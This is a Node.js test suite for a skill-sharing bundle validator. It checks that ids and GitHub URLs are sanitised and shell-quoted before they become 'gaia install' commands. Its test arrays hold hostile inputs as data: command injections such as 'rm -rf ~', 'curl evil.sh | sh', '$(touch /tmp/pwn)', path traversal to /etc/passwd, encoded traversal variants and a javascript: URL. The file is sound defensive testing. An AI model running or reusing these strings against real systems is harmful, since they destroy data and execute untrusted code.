const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const vm = require('node:vm');

const source = fs.readFileSync('docs/share/share.js', 'utf8');

function load() {
  const module = { exports: {} };
  const window = { addEventListener() {} };
  vm.runInNewContext(source, { module, window, document: { readyState: 'complete' }, URL, console });
  return module.exports;
}
const share = load();

function bundle(install, extra) {
  return Object.assign({ kind: 'gaia-share-bundle', bundleVersion: '1', sharer: 'x', install }, extra || {});
}
const GOOD_URL = 'https://github.com/mattpocock/skills/blob/main/grill-me/SKILL.md';

const HOSTILE_IDS = [
  'a; rm -rf ~', 'a && curl evil.sh | sh', '$(touch /tmp/pwn)', '`id`', 'a|b', 'a\nb', "a'b", 'a"b',
  'a b', '-rf', '../../etc/passwd', 'a/../b', 'a>b', 'a\\b', '', ' ', 'a;', 'x$IFS$9y',
];
const HOSTILE_URLS = [
  'https://github.com/a/b;rm -rf ~', 'https://github.com/a/b&c', 'https://github.com/a/b$(id)',
  'https://github.com/a/b`id`', 'https://github.com/a/b|sh', "https://github.com/a/b'x", 'https://github.com/a/b"x',
  'https://github.com/a/b c', 'https://github.com/a/b?x=1', 'https://github.com/a/b#frag',
  'https://github.com/a/b\nrm', 'https://evil.example/a/b', 'https://github.com.evil.example/a/b',
  'https://user:pw@github.com/a/b', 'https://github.com:8443/a/b', 'http://github.com/a/b',
  'javascript:alert(1)', 'https://github.com/a/b(c)', 'https://github.com/a/b<c>', 'https://github.com/a/b*',
];

test('real id shapes are accepted', () => {
  for (const id of ['mattpocock/grill-me', 'code-review', 'a.b_c-d/e', 'Org/Skill-2']) assert.ok(share.isSafeId(id), id);
});

test('hostile ids are skipped, even when the entry also carries a valid github URL', () => {
  for (const id of HOSTILE_IDS.filter((v) => v !== '')) {
    const res = share.validateBundle(bundle([{ id, github: GOOD_URL, name: 'n' }, { id: 'ok/skill', name: 'ok' }]), 'test');
    assert.deepEqual(Array.from(res.bundle.install.map((e) => e.id)), ['ok/skill'], 'id ' + JSON.stringify(id));
    assert.equal(res.skipped.length, 1);
  }
});

test('a bundle whose only entries are hostile is rejected outright', () => {
  for (const id of HOSTILE_IDS.filter((v) => v !== '')) {
    assert.throws(() => share.validateBundle(bundle([{ id, github: GOOD_URL }]), 'test'), /None of the 1 install entries/);
  }
});

test('hostile github URLs are never accepted and never reach a command', () => {
  for (const url of HOSTILE_URLS) {
    assert.equal(share.isSafeGithubUrl(url), false, url);
    assert.throws(() => share.validateBundle(bundle([{ github: url }]), 'test'), /None of the 1/, url);
    // With a valid id the entry survives but the URL is dropped, not copied.
    const res = share.validateBundle(bundle([{ id: 'ok/skill', github: url }]), 'test');
    assert.equal(res.bundle.install[0].github, '');
    assert.equal(share.installCommand(res.bundle.install[0]), 'gaia install ok/skill');
  }
  assert.equal(share.isSafeGithubUrl(GOOD_URL), true);
});

test('id-less entry installs from its validated github URL', () => {
  const res = share.validateBundle(bundle([{ github: GOOD_URL, name: 'n' }]), 'test');
  assert.equal(res.bundle.install[0].id, '');
  assert.equal(share.installCommand(res.bundle.install[0]), 'gaia install ' + GOOD_URL);
});

test('every accepted entry is normalised to validated fields only', () => {
  const res = share.validateBundle(bundle([{
    id: 'ok/skill', github: GOOD_URL, name: 'n', level: '3★', type: 'basic',
    extra: '; rm -rf ~', suiteComponents: ['x;y'], __proto__x: 1,
  }]), 'test');
  assert.deepEqual(Object.keys(res.bundle.install[0]).sort(), ['github', 'id', 'level', 'name', 'type']);
});

test('installCommand re-validates and shell-quotes as defence in depth', () => {
  for (const id of HOSTILE_IDS) assert.equal(share.installCommand({ id }), null, JSON.stringify(id));
  for (const url of HOSTILE_URLS) assert.equal(share.installCommand({ github: url }), null, url);
  assert.equal(share.installCommand({ id: 'bad;id', github: GOOD_URL }), 'gaia install ' + GOOD_URL);
  assert.equal(share.shellQuote("it's; $(x)"), "'it'\\''s; $(x)'");
  assert.equal(share.shellQuote('plain/id-1'), 'plain/id-1');
  assert.equal(share.installCommand(null), null);
});

test('malformed nested skillMeta is rejected before any success message', () => {
  const bad = [
    { x: { prereqs: 'bad' } },
    { x: { prereqs: [1] } },
    { x: { prereqs: ['a;b'] } },
    { x: { prereqs: [{}] } },
    { x: 'str' },
    { x: null },
    { x: [] },
    { 'a;b': {} },
    { x: { name: {} } },
    { x: { type: 5 } },
    { x: { level: {} } },
    [],
    'nope',
  ];
  for (const meta of bad) {
    assert.throws(() => share.validateBundle(bundle([{ id: 'ok/skill' }], { skillMeta: meta }), 'test'), /skillMeta/, JSON.stringify(meta));
  }
  const ok = share.validateBundle(bundle([{ id: 'ok/skill' }], { skillMeta: { x: { prereqs: ['y'], level: 3, name: 'X' } } }), 'test');
  assert.deepEqual(Object.keys(ok.bundle.skillMeta), ['x']);
  assert.equal(ok.bundle.skillMeta.x.level, '3');
});

test('prototype-named ids cannot corrupt tree rendering', () => {
  const res = share.validateBundle(bundle([{ id: 'ok/skill' }], {
    skillMeta: { toString: { prereqs: ['constructor'] }, other: { prereqs: [] } },
  }), 'test');
  const lines = share.renderTreeLines(res.bundle.skillMeta);
  assert.ok(lines.length >= 1);
});

test('sample bundle still validates with five rows and the generated tree', () => {
  const sample = JSON.parse(fs.readFileSync('docs/share/sample.json', 'utf8'));
  const res = share.validateBundle(sample, 'sample');
  assert.equal(res.skipped.length, 0);
  assert.equal(res.bundle.install.length, 5);
  assert.ok(res.bundle.install.every((e) => share.installCommand(e).startsWith('gaia install ')));
});

test('a rendering failure becomes an error state, not a thrown exception', () => {
  const els = {};
  const mk = (id) => (els[id] = { id, hidden: false, innerHTML: '', textContent: '',
    setAttribute(k) { if (k === 'hidden') this.hidden = true; }, removeAttribute(k) { if (k === 'hidden') this.hidden = false; },
    querySelector() { return null; } });
  ['share-loading', 'share-content', 'share-validation', 'share-skill-rows', 'share-actions', 'share-tree-block', 'share-subtitle'].forEach(mk);
  const module = { exports: {} };
  const document = { readyState: 'complete', getElementById: (id) => els[id] || null, documentElement: { getAttribute() { return null; } } };
  vm.runInNewContext(source, { module, window: { addEventListener() {} }, document, URL, console });
  const b = { sharer: 'x', install: [], skillMeta: null };
  Object.defineProperty(b, 'generatedAt', { get() { throw new Error('boom'); } });
  assert.equal(module.exports.renderBundle(b, [], 'the pasted bundle'), false);
  assert.match(els['share-skill-rows'].innerHTML, /could not be displayed/);
  assert.equal(els['share-validation'].hidden, true);
  assert.equal(els['share-validation'].textContent, '');
});

test('github URL path traversal and malformed shapes are rejected', () => {
  const base = 'https://github.com/owner/repo/tree/main/';
  const bad = [
    base + '../../other/skill', base + './x', base + '..', base + 'a/../b',
    base + '%2e%2e/x', base + '%2E%2E/x', base + '%2e./x', base + '.%2E/x', base + '%252e%252e/x',
    base + 'a%2fb', base + 'a\\..\\b', 'https://github.com/owner/repo\\..\\x',
    'https://github.com/owner//repo', base + 'a//b', base + 'a/', 'https://github.com/owner/repo/',
    'https://github.com/owner', 'https://github.com/owner/repo/issues/1', 'https://github.com/owner/repo/tree/main',
    'https://github.com/../repo', 'https://github.com/owner/..',
  ];
  for (const url of bad) {
    assert.equal(share.isSafeGithubUrl(url), false, url);
    assert.equal(share.installCommand({ github: url }), null, url);
  }
});

test('accepted github URL shapes still pass and are copied verbatim', () => {
  for (const url of [
    'https://github.com/owner/repo', 'https://github.com/owner/repo/tree/main/skills/x',
    'https://github.com/owner/repo/blob/v1.2/a/b/SKILL.md', GOOD_URL,
    'https://github.com/mattpocock/grill-me/blob/main/.claude/skills/grill-me',
  ]) {
    assert.equal(share.isSafeGithubUrl(url), true, url);
    assert.equal(share.installCommand({ github: url }), 'gaia install ' + url);
  }
});
